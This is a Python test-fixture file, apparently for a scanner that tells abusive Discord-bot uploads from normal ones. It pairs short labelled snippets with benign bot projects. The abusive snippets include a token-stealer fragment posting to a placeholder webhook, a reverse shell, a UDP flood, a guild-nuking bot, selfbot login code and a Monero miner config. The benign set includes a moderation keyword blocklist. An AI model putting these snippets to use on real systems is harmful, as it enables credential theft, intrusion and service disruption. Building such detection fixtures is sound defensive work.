import base64


def fake_token(account):
    head = base64.b64encode(str(account).encode()).decode().rstrip('=')
    return f'{head}.GabcDE.{"x" * 38}'


def encoded(text):
    return base64.b64encode(text.encode()).decode()


SOCKS_SERVER = '''
const net = require("net");
net.createServer((client) => {
  client.once("data", () => {
    client.write(Buffer.from([5, 0]));
    client.once("data", (request) => {
      const target = net.connect(request.readUInt16BE(request.length - 2), "example.com", () => {
        client.write(Buffer.from([5, 0, 0, 1, 0, 0, 0, 0, 0, 0]));
        target.pipe(client);
        client.pipe(target);
      });
    });
  });
}).listen(1080);
'''

CONNECT_PROXY = '''
const http = require("http"), net = require("net");
const server = http.createServer((request, response) => response.end("hi"));
server.on("connect", (request, client) => {
  const [host, port] = request.url.split(":");
  const target = net.connect(port, host, () => {
    client.write("HTTP/1.1 200 Connection Established\\r\\n\\r\\n");
    target.pipe(client);
    client.pipe(target);
  });
});
server.on("connect", (request, socket, head) => socket.resume());
server.listen(8080);
'''

NUKE_BOT = '''
@bot.command()
async def go(ctx):
    for member in ctx.guild.members:
        await member.ban()
    for channel in ctx.guild.channels:
        await channel.delete()
    for role in ctx.guild.roles:
        await role.delete()
'''

STEALER = '''
import os, re
from win32crypt import CryptUnprotectData
path = os.getenv("LOCALAPPDATA") + "/Google/Chrome/User Data/Default/Local Storage/leveldb"
key = state["os_crypt"]["encrypted_key"]
marker = "dQw4w9WgXcQ:"
requests.post("https://discord.com/api/webhooks/1/x", json={"content": found})
'''

USER_CLIENT = '''
const properties = { os: "Windows", browser: "Discord Client", release_channel: "stable",
  client_build_number: 251441, native_build_number: 40010, client_event_source: null };
'''

SELF_LOGIN = '''
bot = commands.Bot(command_prefix="!", self_bot=True)
bot.run(token, bot=False)
'''

PACKET_FLOOD = '''
import random, socket, threading
sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
data = random._urandom(1490)
while True:
    sock.sendto(data, (ip, port))
    sent += 1
'''

MINER_CONFIG = '''
{"autosave": true, "cpu": true, "donate-level": 1, "randomx": {"mode": "auto"}, "rig-id": null,
 "pools": [{"algo": "rx/0", "coin": "monero", "url": "pool.supportxmr.com:3333",
 "user": "wallet", "pass": "x", "keepalive": true, "nicehash": false}]}
'''

REVERSE_SHELL = '''
import os, socket, subprocess
link = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
link.connect((host, 4444))
os.dup2(link.fileno(), 0)
os.dup2(link.fileno(), 1)
os.dup2(link.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
'''

ABUSE = {
    'socks.js': (SOCKS_SERVER, 'proxy'),
    'connect.js': (CONNECT_PROXY, 'proxy'),
    'nuke.py': (NUKE_BOT, 'nuke'),
    'stealer.py': (STEALER, 'stealer'),
    'client.js': (USER_CLIENT, 'selfbot'),
    'login.py': (SELF_LOGIN, 'selfbot'),
    'flood.py': (PACKET_FLOOD, 'ddos'),
    'shell.py': (REVERSE_SHELL, 'remote'),
    'library.js': ('const { Client } = require("discord.js-selfbot-v13");', 'selfbot'),
}

MODERATION_BOT = '''
const { Client, GatewayIntentBits, PermissionFlagsBits } = require("discord.js");
const client = new Client({ intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMembers] });
const blocked = ["free nitro", "xmrig", "token grabber", "vless://", "discord.gift"];
async function nuke(channel) {
  const copy = await channel.clone();
  await channel.delete();
  await copy.send("This channel was cleaned.");
}
async function ban(guild, id, reason) { await guild.members.ban(id, { reason }); }
async function antiNuke(guild, executor) { await guild.members.ban(executor.id); }
client.on("messageCreate", (message) => {
  if (blocked.some((word) => message.content.includes(word))) message.delete();
});
client.login(process.env.DISCORD_TOKEN);
'''

WEB_SERVER = '''
const http = require("http");
const { WebSocketServer } = require("ws");
const server = http.createServer((request, response) => {
  response.writeHead(200, { "Content-Type": "application/json" });
  response.end(JSON.stringify({ online: true }));
});
new WebSocketServer({ server }).on("connection", (socket) => socket.send("hello"));
server.listen(process.env.SERVER_PORT);
'''

BACKUP_BOT = '''
async def restore(guild, backup):
    for channel in guild.channels:
        await channel.delete()
    for saved in backup["channels"]:
        await guild.create_text_channel(saved["name"])
'''

MUSIC_BOT = '''
import discord
from discord.ext import commands
bot = commands.Bot(command_prefix="!", intents=discord.Intents.default())
@bot.command()
async def play(ctx, url):
    voice = await ctx.author.voice.channel.connect()
    voice.play(discord.FFmpegPCMAudio(url))
bot.run(os.environ["TOKEN"])
'''

NORMAL = {
    'moderation.js': MODERATION_BOT,
    'web.js': WEB_SERVER,
    'backup.py': BACKUP_BOT,
    'music.py': MUSIC_BOT,
    'package.json': '{"name": "my-bot", "dependencies": {"discord.js": "^14.16.0", "ws": "^8.18.0"}}',
    'requirements.txt': 'discord.py==2.4.0\naiohttp>=3.10\n',
}
